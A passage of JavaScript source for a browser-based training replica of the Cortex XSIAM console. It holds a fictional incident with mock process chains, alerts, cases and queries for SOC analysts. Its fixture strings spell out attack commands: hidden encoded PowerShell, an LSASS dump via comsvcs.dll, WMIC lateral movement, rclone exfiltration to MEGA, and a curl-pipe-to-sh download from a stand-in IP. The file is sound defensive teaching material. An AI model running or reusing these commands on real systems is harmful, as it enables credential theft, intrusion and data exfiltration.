// Autor: Athan Espinoza — XSIAM Analyst Lab (https://github.com/athomo001/xsiam-preparacion)
/**
 * Consola: réplica simplificada y clicable de la interfaz de Cortex XSIAM, con misiones guiadas.
 * Usa el mismo caso ficticio del Lab XQL ("Operación Factura", js/mock-data.js). Nada sale del navegador.
 * Los nombres de pantallas, menús y acciones siguen las capturas del curso (js/console-shots.js enlaza cada captura).
 * Las pantallas con formularios están en js/console-screens.js y los pasos de cada imagen de Estudio en js/console-guides.js.
 * shortcut: solo cubre las pantallas más usadas por el analista; agregar una = una función en SCREENS y su entrada en INFO.
 */
(function () {
  'use strict';

  const DATA = window.XQL_CATALOG.datasets;
  const esc = s => String(s === null || s === undefined ? '' : s).replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
  const hhmm = t => new Date(t).toISOString().slice(11, 19);
  const SEV = ['critical', 'high', 'medium', 'low', 'informational'];
  const cap = s => s[0].toUpperCase() + s.slice(1);

  // ---------------------------------------------------------------- datos
  // Cadenas de causalidad por equipo: coinciden con los eventos de xdr_data
  const CHAINS = {
    'WS-FIN-07': { cgo: 'word', nodes: [
      { id: 'outlook', name: 'OUTLOOK.EXE', time: '09:12:31', cmd: 'OUTLOOK.EXE', wf: 'Benign', spawner: true, issues: [], acts: [['Process', 'Abrió WINWORD.EXE']],
        why: 'Es el programa de correo del usuario. Solo abrió el adjunto, igual que abre cualquier otro: por eso no es el culpable.' },
      { id: 'word', parent: 'outlook', name: 'WINWORD.EXE', time: '09:12:31', cmd: '"WINWORD.EXE" /n "C:\\Users\\mrojas\\...\\Factura_Oct.docm"', wf: 'Benign', issues: [1002], acts: [['File', 'Abrió Factura_Oct.docm (con macros)'], ['Process', 'Lanzó powershell.exe']],
        why: 'Es el CGO: de aquí cuelga todo lo malo. Word es legítimo, pero el documento con macros lo usó para empezar el ataque.' },
      { id: 'ps', parent: 'word', name: 'powershell.exe', time: '09:13:02', cmd: 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A...', wf: 'Benign', issues: [1001], acts: [['Network', '185.220.101.47:443 (cdn-update-check.com)'], ['File', 'Escribió C:\\Users\\mrojas\\AppData\\Roaming\\upd.dll']],
        why: 'PowerShell oculto (-w hidden) y con el comando codificado (-enc): quiere pasar inadvertido. Descarga la DLL maliciosa.' },
      { id: 'dll', parent: 'ps', name: 'rundll32.exe', time: '09:14:22', cmd: 'rundll32.exe C:\\Users\\mrojas\\AppData\\Roaming\\upd.dll,Start', wf: 'Malware', issues: [1003, 1004], acts: [['Network', '185.220.101.47:443 (comando y control)'], ['Registry', 'HKCU\\...\\CurrentVersion\\Run → Updater']],
        why: 'rundll32 es de Windows, pero ejecuta upd.dll, que WildFire marca como malware. Habla con el atacante y se asegura de arrancar con Windows.' },
      { id: 'dump', parent: 'dll', name: 'rundll32.exe', time: '09:20:12', cmd: 'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Users\\Public\\ls.dmp full', wf: 'Benign', issues: [1005], acts: [['File', 'Creó C:\\Users\\Public\\ls.dmp (memoria de LSASS)']],
        why: 'Copia la memoria de LSASS, donde Windows guarda credenciales. Así roba la cuenta svc_backup.' },
      { id: 'wmic', parent: 'dll', name: 'WMIC.exe', time: '09:31:05', cmd: 'wmic /node:10.10.30.12 /user:ACME\\svc_backup process call create "cmd.exe /c whoami"', wf: 'Benign', issues: [], acts: [['Network', 'Ejecución remota en 10.10.30.12 (SRV-FILE-02)']],
        why: 'Movimiento lateral: con la cuenta robada ejecuta comandos en otro equipo, SRV-FILE-02.' },
    ] },
    'SRV-FILE-02': { cgo: 'wmi', nodes: [
      { id: 'wmi', name: 'WmiPrvSE.exe', time: '09:31:08', cmd: 'C:\\Windows\\System32\\wbem\\WmiPrvSE.exe', wf: 'Benign', issues: [1006], acts: [['Process', 'Lanzó cmd.exe, 7z.exe y rclone.exe']],
        why: 'Es el CGO en este equipo: el servicio WMI recibió las órdenes remotas que venían de WS-FIN-07.' },
      { id: 'cmd', parent: 'wmi', name: 'cmd.exe', time: '09:31:08', cmd: 'cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt', wf: 'Benign', issues: [], acts: [['File', 'Escribió C:\\Windows\\Temp\\o.txt']], why: 'El atacante comprueba con qué cuenta está trabajando.' },
      { id: 'zip', parent: 'wmi', name: '7z.exe', time: '10:02:44', cmd: '7z.exe a -pAcme2026! C:\\Windows\\Temp\\fin.7z D:\\Shares\\Finanzas\\*', wf: 'Benign', issues: [], acts: [['File', 'Creó C:\\Windows\\Temp\\fin.7z']], why: 'Comprime con contraseña la carpeta de Finanzas para llevársela.' },
      { id: 'rclone', parent: 'wmi', name: 'rclone.exe', time: '10:05:10', cmd: 'rclone.exe copy C:\\Windows\\Temp\\fin.7z mega:bk --no-check-certificate', wf: 'Grayware', issues: [1007, 1008], acts: [['Network', '45.137.21.9:443 (subida a MEGA)']], why: 'Exfiltración: sube el archivo a una nube externa.' },
    ] },
    'SRV-WEB-01': { cgo: 'php', nodes: [
      { id: 'php', name: 'php-fpm', time: '13:40:03', cmd: 'php-fpm: pool www', wf: 'Benign', issues: [1011], acts: [['Process', 'Lanzó bash']], why: 'Es el CGO: el servidor web nunca debería abrir una consola. Suele indicar una web shell.' },
      { id: 'bash', parent: 'php', name: 'bash', time: '13:40:03', cmd: 'bash -c curl -s http://198.51.100.23/x.sh | sh', wf: 'Benign', issues: [], acts: [['Process', 'Lanzó curl']], why: 'Descarga y ejecuta un script de internet en un solo paso.' },
      { id: 'curl', parent: 'bash', name: 'curl', time: '13:40:04', cmd: 'curl -s http://198.51.100.23/x.sh', wf: 'Benign', issues: [], acts: [['Network', '198.51.100.23:80']], why: 'Trae el script del servidor del atacante.' },
    ] },
    'WS-HR-03': { cgo: 'psh', nodes: [
      { id: 'exp', name: 'explorer.exe', time: '08:00:00', cmd: 'C:\\Windows\\explorer.exe', wf: 'Benign', spawner: true, issues: [], acts: [['Process', 'Abrió PowerShell.exe']], why: 'Es el escritorio de Windows: abre todo lo que el usuario abre. Es un spawner, no el culpable.' },
      { id: 'psh', parent: 'exp', name: 'PowerShell.exe', time: '11:02:00', cmd: 'PowerShell.exe Get-Printer', wf: 'Benign', issues: [1014], acts: [], why: 'Solo lista las impresoras. Es raro en la empresa, pero inofensivo: un falso positivo.' },
    ] },
  };
  // Issues del firewall o de identidad sin registros del agente: no hay procesos que mostrar
  const chainOf = i => { const c = CHAINS[i.host_name]; return c && c.nodes.some(n => n.issues.includes(i.alert_id)) ? c : null; };
  // Datos fijos de cada proceso de la tarjeta: PID, ruta, firma y hashes (deterministas, no son reales)
  const seed = (str, mod) => [...str].reduce((a, c) => (a * 31 + c.charCodeAt(0)) % mod, 7);
  const hexOf = (str, n) => { let h = seed(str, 2147483647); return Array.from({ length: n }, () => { h = (h * 1103515245 + 12345) % 2147483648; return '0123456789abcdef'[(h >>> 16) & 15]; }).join(''); };
  const pidOf = n => 1000 + seed(n.id + n.time, 8000);
  const PATHS = { 'OUTLOOK.EXE': 'C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE', 'WINWORD.EXE': 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', 'WmiPrvSE.exe': 'C:\\Windows\\System32\\wbem\\WmiPrvSE.exe',
    '7z.exe': 'C:\\Program Files\\7-Zip\\7z.exe', 'rclone.exe': 'C:\\Windows\\Temp\\rclone.exe', 'php-fpm': '/usr/sbin/php-fpm8.1', bash: '/usr/bin/bash', curl: '/usr/bin/curl', 'explorer.exe': 'C:\\Windows\\explorer.exe', 'PowerShell.exe': 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'powershell.exe': 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' };
  const procOf = (ch, n, host) => { const par = ch.nodes.find(x => x.id === n.parent), linux = /^\//.test(PATHS[n.name] || '');
    return { Path: PATHS[n.name] || `C:\\Windows\\System32\\${n.name}`, 'Parent Pid': par ? pidOf(par) : 4, Md5: hexOf(n.name, 32), 'Running Time': `${n.time} - still running`, 'Wildfire Score': n.wf, Sha256: hexOf(n.name + 'sha', 64),
      Username: (DATA.xdr_data.rows.find(r => r.agent_hostname === host && r.actor_process_image_name === n.name) || {}).actor_effective_username || (linux ? 'www-data' : 'NT AUTHORITY\\SYSTEM'),
      Signature: linux ? 'N/A' : /rclone|7z/.test(n.name) ? 'Unsigned' : 'Signed by Microsoft Corporation', Cmd: n.cmd, 'Autofocus Tags': n.wf === 'Malware' ? 'CobaltStrike' : n.name === 'rclone.exe' ? 'Rclone, Exfiltration' : '—', Pid: pidOf(n) }; };
  // Eventos del proceso elegido: filas de xdr_data cuyo actor es ese proceso (si hay dos con el mismo nombre, cada uno se queda con su tramo de tiempo)
  const sec = t => t.split(':').reduce((a, b) => a * 60 + Number(b), 0);
  function nodeEvents(ch, n, host) {
    const same = ch.nodes.filter(x => x.name === n.name).map(x => sec(x.time)).sort((a, b) => a - b), from = sec(n.time), to = same.find(t => t > from) || 1e9;
    return DATA.xdr_data.rows.filter(r => r.agent_hostname === host && r.actor_process_image_name === n.name).map(r => ({ r, t: sec(new Date(r._time).toISOString().slice(11, 19)) })).filter(x => x.t >= from && x.t < to).map(x => x.r);
  }
  const DATA_SRC = { 'XDR Agent': 'PANW/XDR Agent', 'XDR BIOC': 'PANW/XDR Agent', 'XDR Analytics': 'PANW/XDR Agent', 'XDR Analytics BIOC': 'PANW/XDR Agent', 'XDR IOC': 'PANW/XDR Agent', Firewall: 'PANW/NGFW', 'Identity Analytics': 'Okta', Correlation: 'XQL Correlation', 'Cloud Analytics': 'AWS CloudTrail' };
  const cgoName = i => { const ch = chainOf(i); return ch ? ch.nodes.find(n => n.id === ch.cgo).name : ''; };

  // upd: horas desde la última actualización; open: días abierto; tags: [sigla, valor] (DS = data source, EG = endpoint group, ET = etiqueta)
  const CASES = [
    { id: 214, name: "'Cobalt Strike Beacon C2 Traffic Detection' along with 7 other issues", sev: 'critical', score: 92, starred: true, upd: 2, open: 1,
      tags: [['DS', 'PANW/XDR Agent'], ['DS', 'PANW/NGFW'], ['EG', 'Finanzas'], ['EG', 'Servidores'], ['ET', 'Analyst-1']] },
    { id: 221, name: "'Web server process spawned a shell' generated by XDR BIOC", sev: 'high', score: 74, upd: 5, open: 1, tags: [['DS', 'PANW/XDR Agent'], ['EG', 'DMZ']] },
    { id: 209, name: "'Brute force followed by successful login' along with 2 other issues", sev: 'high', score: 68, upd: 20, open: 2, status: 'In Progress', assignee: 'XDR LABS', tags: [['DS', 'Okta'], ['ET', 'Identity']] },
    { id: 218, name: "'EICAR Test File' along with 2 other issues", sev: 'low', score: 15, upd: 30, open: 3, tags: [['DS', 'PANW/NGFW'], ['DS', 'PANW/XDR Agent'], ['EG', 'RRHH']] },
    { id: 203, name: "'TCP Port Scan' generated by Firewall", sev: 'medium', score: 20, upd: 192, open: 8, status: 'Resolved', reason: 'True Positive', assignee: 'admin.soc', tags: [['DS', 'PANW/NGFW']] },
  ];
  const USERS = ['Tú', 'admin.soc', 'analista.n1', 'XDR LABS'];
  // Razones de SmartScore: [texto, sube (true) o baja]; ins: insights de prevalencia
  const SMART = {
    214: { why: [['A rare alert or a rare combination of alerts was detected', 1], ['Multiple alert types were detected', 1], ['Suspicious application behavior was detected', 1], ['Alerts from multiple sources were detected', 1], ['Malware was detected', 1]],
      ins: ['upd.dll was seen on 1 of 10 endpoints in the last 30 days', 'rundll32.exe loading a DLL from AppData is rare in the organization', '185.220.101.47 was never contacted before by the organization', 'rclone.exe was never executed before in the organization'] },
    221: { why: [['Suspicious application behavior was detected', 1], ['A rare alert or a rare combination of alerts was detected', 1]], ins: ['php-fpm spawning bash was never seen before in the organization'] },
    209: { why: [['Alerts from multiple sources were detected', 1], ['Suspicious login behavior was detected', 1]], ins: ['jtorres@acme.com never logged in from this country before'] },
    218: { why: [['A common alert or a common alert combination was detected', 0]], ins: [] },
    203: { why: [['A common alert or a common alert combination was detected', 0]], ins: [] },
  };
  const TACTICS14 = ['Reconnaissance', 'Resource Development', 'Initial Access', 'Execution', 'Persistence', 'Privilege Escalation', 'Defense Evasion', 'Credential Access', 'Discovery', 'Lateral Movement', 'Collection', 'Command and Control', 'Exfiltration', 'Impact'];
  const TECH_NAME = { T1059: 'Command and Scripting Interpreter', T1204: 'User Execution', T1218: 'System Binary Proxy Execution', T1071: 'Application Layer Protocol', T1003: 'OS Credential Dumping', T1047: 'Windows Management Instrumentation', T1567: 'Exfiltration Over Web Service', T1110: 'Brute Force', T1556: 'Modify Authentication Process', T1505: 'Server Software Component', T1046: 'Network Service Discovery', T1078: 'Valid Accounts' };
  // War Room: los scripts que ofrece el autocompletado de "!" (args con * son obligatorios)
  const SCRIPTS = [
    ['AddDBotScoreToContext', 'Adds a DBot score to the context data for an indicator.', [['indicator*', 'The indicator value.'], ['indicatorType*', 'IP, File, Domain or URL.'], ['score*', '0 Unknown, 1 Good, 2 Suspicious, 3 Bad.'], ['vendor*', 'Who gave the score.']]],
    ['AddEvidence', 'Adds the selected entries to the case Evidence Board.', [['description', 'Why this is evidence.'], ['entryIDs*', 'The War Room entries to add.'], ['tags', 'Tags for the evidence.']]],
    ['AddKeyToList', 'Adds or replaces a key/value pair in a list.', [['listName*', 'The list to change.'], ['keyName*', 'The key.'], ['value', 'The value.']]],
    ['ADGetUser (Deprecated)', 'Use ad-get-user instead. Retrieves a user from Active Directory.', [['username', 'The sAMAccountName.'], ['email', 'The user email.']]],
    ['ip', 'Checks the reputation of an IP address in the enabled threat intel integrations.', [['ip*', 'The IP address to check.']]],
    ['domain', 'Checks the reputation of a domain.', [['domain*', 'The domain to check.']]],
    ['file', 'Checks the reputation of a file hash.', [['file*', 'MD5, SHA1 or SHA256.']]],
    ['Print', 'Prints text to the War Room (Markdown supported).', [['value*', 'The text to print.']]],
    ['Set', 'Sets a value in the case context under the given key.', [['key*', 'The key to set.'], ['value*', 'The value.'], ['append', 'true to append to an existing key.']]],
    ['SearchCasesV2', 'Searches for cases with the given filters.', [['id', 'Case IDs.'], ['status', 'New, In Progress or Resolved.'], ['severity', 'Case severity.']]],
  ];
  const WHY_IN_CASE = { 1001: 'abre el caso', 1002: 'comparte la cadena de causalidad (mismo CID)', 1003: 'comparte la cadena de causalidad (mismo CID)', 1004: 'comparte el host y el CID', 1005: 'comparte la cadena de causalidad (mismo CID)',
    1006: 'viene de un proceso del caso: movimiento lateral desde WS-FIN-07', 1007: 'comparte el host y el usuario svc_backup', 1008: 'comparte el hash de rclone.exe' };
  const TACTICS = ['Initial Access', 'Execution', 'Persistence', 'Defense Evasion', 'Credential Access', 'Discovery', 'Lateral Movement', 'Command and Control', 'Exfiltration'];
  const TACTIC = { 1001: 'Execution', 1002: 'Execution', 1003: 'Defense Evasion', 1004: 'Command and Control', 1005: 'Credential Access', 1006: 'Lateral Movement', 1007: 'Exfiltration', 1008: 'Exfiltration', 1009: 'Credential Access', 1010: 'Credential Access', 1011: 'Persistence', 1012: 'Discovery', 1014: 'Execution', 1016: 'Privilege Escalation' };
  // [nombre, veredicto WildFire o reputación, hash corto, firmante, VirusTotal, issues donde aparece]; sin hash = IP o dominio
  const ARTIFACTS = {
    214: [['upd.dll', 'Malware', 'a3f1...9c2e', '', '41/75', [1003, 1004]], ['rclone.exe', 'Grayware', 'e5b2...7a10', '', '12/75', [1007, 1008]], ['powershell.exe', 'Benign', '840e...08e3', 'Microsoft Windows', 'Unknown', [1001]],
      ['WINWORD.EXE', 'Benign', 'c71b...5d04', 'Microsoft Corporation', '0/75', [1002]], ['185.220.101.47', 'Malicious', '', '', '14/94', [1004]], ['cdn-update-check.com', 'Malicious', '', '', '9/94', [1001]], ['45.137.21.9', 'Suspicious', '', '', '3/94', [1007]]],
    221: [['x.sh', 'Unknown', '5d0c...e113', '', 'Unknown', [1011]], ['198.51.100.23', 'Malicious', '', '', '7/94', [1011]]], 209: [['103.152.220.14', 'Malicious', '', '', '11/94', [1009]]],
    218: [['eicar.com', 'Malware', '275a...0f0f', '', '66/75', [1013]], ['PowerShell.exe', 'Benign', '840e...08e3', 'Microsoft Windows', 'Unknown', [1014]]], 203: [['91.240.118.172', 'Suspicious', '', '', '2/94', [1012]]],
  };
  const REPUTATION = { '185.220.101.47': 'Malicious', '45.137.21.9': 'Suspicious', '198.51.100.23': 'Malicious', '103.152.220.14': 'Malicious', '8.8.8.8': 'Benign' };
  const OS = { AGENT_OS_WINDOWS: 'Windows', AGENT_OS_LINUX: 'Linux', AGENT_OS_MAC: 'macOS' };

  // Playbook como flujo: #2 es condicional (YES sigue con el analista, ELSE cierra); #3 espera la respuesta de una persona
  const PLAYBOOK = [
    { id: 'hash', n: 1, type: 'SCRIPT', name: 'Get file verdict from WildFire', out: 'upd.dll → Malware' },
    { id: 'cond', n: 2, type: 'CONDITION', name: 'Is the verdict Malware?', out: '' },
    { id: 'ask', n: 3, type: 'DATA COLLECTION', name: 'Ask the analyst: isolate the endpoint?', out: '' },
    { id: 'iso', n: 4, type: 'SCRIPT', name: 'Isolate Endpoint', out: '' },
    { id: 'note', n: 5, type: 'SCRIPT', name: 'Write the summary to the War Room', out: 'Summary added' },
    { id: 'close', n: 6, type: 'SCRIPT', name: 'Close Issue as False Positive', out: '' },
  ];
  const QUICK = ['Create Jira Ticket', 'Isolate Endpoint', 'Quarantine File', 'Restore File From Quarantine', 'Run Malware Scan', 'Retrieve File', 'Run Endpoint Script', 'Terminate CGO', 'Send Teams Message', 'Create ServiceNow Ticket', 'Send Slack Message', 'Set issue severity', 'Set case assignee', 'Send Issue Summary Email', 'Set issue status'];
  const CATEGORY = { 1003: 'Malware', 1013: 'Malware', 1008: 'Malware', 1015: 'Other' };
  // Issue de nube (CloudTrail): su tarjeta de causalidad es la variante cloud, sin procesos
  const CLOUD = { alert_id: 1016, _time: Date.UTC(2026, 9, 14, 12, 4, 51), alert_name: 'Unusual IAM role assumption by identity', alert_source: 'Cloud Analytics', severity: 'medium', host_name: null, user_name: 'ci-deployer', mitre_technique: 'T1078.004 - Cloud Accounts', action: 'DETECTED', incident_id: 209, starred: false,
    cloud: { account: '058264157785', ip: '103.152.220.14', asn: 'AS135377 UCLOUD INFORMATION TECHNOLOGY', geo: 'Hong Kong (HK)', ua: 'aws-cli/2.15.30 Python/3.11.8 Linux/5.15.0', invoker: 'jtorres@acme.com', events: 36 } };

  // Consultas: se ejecutan con el mismo motor del Lab XQL sobre los datos del caso
  const DAY = Date.UTC(2026, 9, 14), HOUR = 3600000;
  const TIMES = { 'Last 24H': [0, 24], 'Oct 14th 08:00 - 12:00': [8, 12], 'Oct 14th 12:00 - 18:00': [12, 18] };
  function runXql(xql, time = 'Last 24H') {
    const [a, b] = TIMES[time], cat = window.XQL_CATALOG;
    const inTime = r => r._time === undefined || (r._time >= DAY + a * HOUR && r._time < DAY + b * HOUR);
    const datasets = Object.fromEntries(Object.entries({ ...cat.datasets, ...window.CONSOLE_DEMO }).map(([k, d]) => [k, { ...d, rows: d.rows.filter(inTime) }]));
    const t0 = performance.now();
    try {
      const { rows, columns, view } = window.XQL.createEngine({ ...cat, datasets }).run(FORMS.fromAlias(xql));
      return { rows, columns, view, sec: ((performance.now() - t0) / 1000).toFixed(3) };
    } catch (e) { return { rows: [], columns: [], sec: '0.000', err: e.message, hint: e.hint || '' }; }
  }
  const fmtDate = ms => { const d = new Date(ms), n = d.getUTCDate(); return `${d.toLocaleString('en', { month: 'short', timeZone: 'UTC' })} ${n}${{ 1: 'st', 2: 'nd', 3: 'rd', 21: 'st', 22: 'nd', 23: 'rd', 31: 'st' }[n] || 'th'} ${d.getUTCFullYear()} ${d.toISOString().slice(11, 19)}`; };
  let seq = 478;
  const hex = n => Array.from({ length: n }, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');
  const newId = () => `qc_${Math.floor(Date.now() / 1000)}_${++seq}`;
  // Una ejecución: siempre estrena Execution ID; el Query ID se hereda si viene de una programación
  function execution(name, xql, o = {}) {
    const r = runXql(xql, o.time);
    return { name, xql, id: o.id || newId(), exec: `${hex(14)}_${3500000 + ++seq}_inv`, status: r.err ? 'Failed' : 'Completed', n: r.err ? '—' : r.rows.length.toLocaleString('en'), by: o.by || 'Tú', sec: r.sec, saved: 'No', ts: fmtDate(o.ts || DAY + 15 * HOUR), time: o.time || 'Last 24H', sched: !!o.sched };
  }
  const C2 = 'dataset = xdr_data\n| filter event_type = ENUM.NETWORK and action_remote_ip in ("185.220.101.47", "45.137.21.9")\n| comp count() as total by agent_hostname, action_remote_ip';
  const SEEDS = () => [
    execution('XQL-QUERY-1786185', 'dataset = xdr_data\n| filter agent_hostname = "WS-FIN-07" and event_type in ("PROCESS", "FILE")\n| fields _time, event_type, agent_hostname, agent_ip_addresses, actor_process_image_name, action_process_image_name, action_file_name, action_process_image_command_line\n| sort asc _time', { ts: DAY + 14.8 * HOUR }),
    execution('XQL-QUERY-1728244', 'dataset = microsoft_windows_raw\n| filter event_id = 4724', { ts: DAY + 14.1 * HOUR, by: 'admin.soc' }),
    execution('XQL-QUERY-1785655', C2, { id: 'qc_1791947100_477', sched: true, ts: DAY + 7 * HOUR, by: 'admin.soc' }),
    execution('XQL-QUERY-1773283', 'dataset = xdr_data\n| filter event_type = ENUM.NETWORK\n| comp count() as total by action_remote_ip\n| sort desc total', { ts: DAY + 6.5 * HOUR }),
    execution('XQL-QUERY-1775531', 'datamodel dataset = okta_sso_raw\n| limit 10', { ts: DAY + 6 * HOUR, by: 'admin.soc' }),
    execution('XQL-QUERY-1718972', 'dataset = xdr_dat\n| limit 10', { ts: DAY + 5.2 * HOUR }),
    execution('XQL-QUERY-1785655', C2, { id: 'qc_1791947100_477', sched: true, ts: DAY - 17 * HOUR, by: 'admin.soc' }),
  ];
  // Inventario: lo que el curso muestra y el dataset endpoints no trae (SO completo, usuario, IPv6, licencia Pro)
  const K8S = { endpoint_name: 'K8S-NODE-01', endpoint_type: 'AGENT_TYPE_KUBERNETES_NODE', os_type: 'AGENT_OS_LINUX', ip_address: '10.10.60.21', agent_version: '8.9.0.12345', endpoint_status: 'CONNECTED', operational_status: 'PROTECTED', is_isolated: 'AGENT_UNISOLATED', group_names: 'Kubernetes', last_seen: DAY + 14.98 * HOUR };
  const OS_FULL = { 'WS-FIN-07': 'Windows 10 Enterprise', 'WS-HR-03': 'Windows 10 Enterprise', 'WS-IT-01': 'Windows 11 Pro', 'SRV-DC-01': 'Windows Server 2022', 'SRV-FILE-02': 'Windows Server 2019', 'SRV-WEB-01': 'Ubuntu 24.04 LTS', 'MAC-DEV-04': 'macOS 14 Sonoma', 'WS-VENTAS-11': 'Windows 10 Pro', 'WS-VENTAS-12': 'Windows 11 Pro', 'LAB-KIOSK-01': 'Windows 10 IoT Enterprise', 'K8S-NODE-01': 'Ubuntu 22.04 LTS' };
  const EP_USER = { 'WS-FIN-07': 'ACME\\mrojas', 'WS-HR-03': 'ACME\\jperez', 'WS-IT-01': 'ACME\\admin.soc', 'MAC-DEV-04': 'ACME\\dvega', 'WS-VENTAS-11': 'ACME\\pmunoz', 'WS-VENTAS-12': 'ACME\\csoto' };
  const epx = e => ({ ...e, isolated: false, alias: '', deleted: false, user: EP_USER[e.endpoint_name] || '', os_full: OS_FULL[e.endpoint_name] || OS[e.os_type], ipv6: `fe80::${e.ip_address.split('.').slice(2).map(n => (+n).toString(16)).join(':')}`, pro: e.agent_version >= '8' });
  const ACTION_SEED = [
    { id: 14, ts: DAY + 8.69 * HOUR, type: 'Malware Scan', target: 'SRV-DC-01', desc: 'Scan SRV-DC-01 for malware', status: 'Completed Successfully' },
    { id: 13, ts: DAY + 7.92 * HOUR, type: 'Live Terminal', target: 'WS-VENTAS-11', desc: 'Initiate Live Terminal on WS-VENTAS-11', status: 'Expired' },
    { id: 12, ts: DAY + 7.4 * HOUR, type: 'Retrieve Issue Data', target: 'WS-HR-03', desc: 'Retrieve issue data from WS-HR-03', status: 'Completed Successfully', files: 'issue_data_WS-HR-03.zip', params: 'Issue 1006 · process memory, related files and event logs' },
    { id: 11, ts: DAY + 6.8 * HOUR, type: 'Add to EDL', target: '', desc: 'Add 2 IP addresses to the external dynamic list', status: 'Completed Successfully' },
    { id: 10, ts: DAY + 6.1 * HOUR, type: 'Endpoint Script Execution', target: 'SRV-WEB-01', desc: 'Run get_process_list on SRV-WEB-01', status: 'Failed' },
    { id: 9, ts: DAY + 5.5 * HOUR, type: 'Change Managing Server', target: 'SRV-FILE-02', desc: 'Change the managing server of SRV-FILE-02', status: 'In Progress (Sent)' },
    { id: 8, ts: DAY + 4.2 * HOUR, type: 'Add to Allow List', target: '', desc: 'Add 1 file to the allow list', status: 'Completed Successfully' },
    { id: 7, ts: DAY - 20 * HOUR, type: 'Cancel Endpoint Isolation', target: 'WS-IT-01', desc: 'Cancel the isolation of WS-IT-01', status: 'Completed Successfully' },
    { id: 6, ts: DAY - 22 * HOUR, type: 'Isolate', target: 'WS-IT-01', desc: 'Isolate WS-IT-01', status: 'Completed Successfully' },
    { id: 5, ts: DAY - 30 * HOUR, type: 'Retrieve Endpoint Files', target: 'SRV-FILE-02', desc: 'Retrieve 1 file from SRV-FILE-02', status: 'Completed Successfully', files: 'files_SRV-FILE-02.zip', params: 'C:\\Shares\\Finanzas\\Factura_Oct.docm' },
    { id: 4, ts: DAY - 50 * HOUR, type: 'Upgrade Agent Version', target: 'LAB-KIOSK-01', desc: 'Upgrade the agent of LAB-KIOSK-01', status: 'Expired', archived: true },
    { id: 3, ts: DAY - 60 * HOUR, type: 'Malware Scan', target: 'WS-VENTAS-12', desc: 'Scan WS-VENTAS-12 for malware', status: 'Completed Successfully', archived: true },
  ];
  const EFL0 = () => [{ k: 'status', op: '=', vs: ['Connected', 'Disconnected'] }];
  const blank = () => ({ name: '', text: '', time: 'Last 24H', res: null, tab: 'Query Results', view: 'Table', gcol: '', spl: null });

  const fresh = () => ({
    ...FORMS.state(), queries: SEEDS(), q: blank(), widgets: [], library: [{ name: 'PowerShell codificado', xql: 'dataset = xdr_data\n| filter event_type = ENUM.PROCESS and action_process_image_command_line contains "-enc"' }],
    sched: [{ name: 'XQL-QUERY-1785655', id: 'qc_1791947100_477', xql: C2, when: 'Daily at 07:00', nextMs: DAY + 31 * HOUR, step: 24 * HOUR, by: 'admin.soc' }, { name: 'XQL-QUERY-1786200', id: 'qc_1791990305_476', xql: 'dataset = endpoints\n| filter endpoint_status != "CONNECTED"', when: 'Every Friday at 05:00', nextMs: DAY + 53 * HOUR, step: 168 * HOUR, by: 'admin.soc' }],
    cols: { queries: ['name', 'exec', 'id', 'status', 'n', 'xql'], sched: ['name', 'when', 'next', 'id'] }, flt: { res: [], queries: [], sched: [] }, sel: null,
    screen: 'dashboard', caseId: 214, tab: 'Overview', filter: 'active', issue: 1001, node: null,
    issues: [...DATA.alerts.rows, CLOUD].map(a => ({ ...a, status: 'New', assignee: 'Unassigned', excluded: false })), ichips: [], ires: true, isel: [], ipanel: null, pbruns: [{ issue: 1001, name: 'Endpoint Enrichment - Generic v2.1', st: 'Completed' }, { issue: 1004, name: 'Block IP - Generic v3', st: 'Completed' }],
    cases: CASES.map(c => ({ status: 'New', assignee: 'Unassigned', ...c, tags: c.tags.slice(), smart: c.score })), cview: 'table', ctag: '', csort: 'upd', cflt: true, cmine: false, ccol: false, tmore: {}, mx: false, mins: true, wf: {}, wtag: '', blocklist: [], allowlist: [],
    endpoints: [...DATA.endpoints.rows, K8S].map(epx), efl: EFL0(), esaved: EFL0(), esel: [], esort: null, ecolv: { name: true, type: true, status: true, os: true, agent: true, ip: true, op: true }, ealias: '', efv: {}, efvals: [],
    actions: ACTION_SEED.map(a => ({ archived: false, ...a })), anext: 15, aview: 'all', acopen: false, aarch: true, aflt: '', asel: [], adet: null, adsel: false, isosel: '', eisocv: '',
    stars: [{ name: 'Críticos', field: 'severity', value: 'critical' }], exclusions: [],
    ioc: [{ v: '185.220.101.47', type: 'IP', sev: 'High', hits: null }, { v: 'cdn-update-check.com', type: 'Domain', sev: 'High', hits: null }],
    bioc: [{ name: 'Memory dumping with comsvcs.dll', kind: 'Process', behavior: 'PROCESS [ Execution AND NAME = rundll32.exe AND PROCESS_NAME = rundll32.exe ]', type: 'Credential Access', sev: 'High', hits: 1, fp: 0, profiles: [] }],
    corr: [{ name: 'Large Upload to Cloud Storage (rclone)', when: 'Every 10 minutes', on: true, act: 'Generate issue', desc: 'rclone sube más de 1 GB a una nube externa', mod: 'Oct 1st 2026 10:12:40', last: 'Oct 14th 2026 14:50:00' }, { name: 'MFA factor deactivated after suspicious login', when: 'Every 20 minutes', on: true, act: 'Generate issue', desc: '', mod: 'Sep 22nd 2026 08:30:11', last: 'Oct 14th 2026 14:40:00' }],
    rulesTab: 'BIOC', jobs: [{ name: 'Revisar salud de integraciones', trigger: 'Time triggered', when: 'Cada día, 06:00', playbook: 'Integration Health Check', runs: 41 }],
    policies: [{ name: 'Todos los Windows', target: 'Platform = Windows', test: e => e.os_type === 'AGENT_OS_WINDOWS', restr: 'Default', malware: 'Windows estándar' }, { name: 'Servidores críticos', target: 'Group = Servidores', test: e => e.group_names === 'Servidores', restr: 'Bloquear USB y Descargas', malware: 'Default' }, { name: 'Windows Default', target: 'Any', test: e => e.os_type === 'AGENT_OS_WINDOWS', restr: 'Default', malware: 'Default', fixed: true }],
    polTest: 'SRV-FILE-02', war: [
      { who: 'Sistema', text: 'Case ID-214 created automatically from issue 1001. Everything done in this case is recorded here.', kind: 'history', t: '09:13:05', tags: [] },
